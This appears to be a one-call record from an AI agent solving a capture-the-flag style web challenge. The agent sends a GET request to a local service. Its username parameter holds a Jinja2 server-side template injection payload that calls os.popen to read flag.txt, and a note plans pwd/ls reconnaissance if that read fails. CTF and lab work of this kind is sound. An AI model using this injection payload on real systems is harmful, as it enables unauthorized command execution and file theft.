# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s; 响应含 flag{ 即读取成功，否则执行 pwd/ls 侦察","directly_call_identifier":"ssti_read_flag_cat","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"flag","method":"GET","query-params":"username={{lipsum.__globals__['os'].popen('cat flag.txt').read()}}","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32828/"}}
```

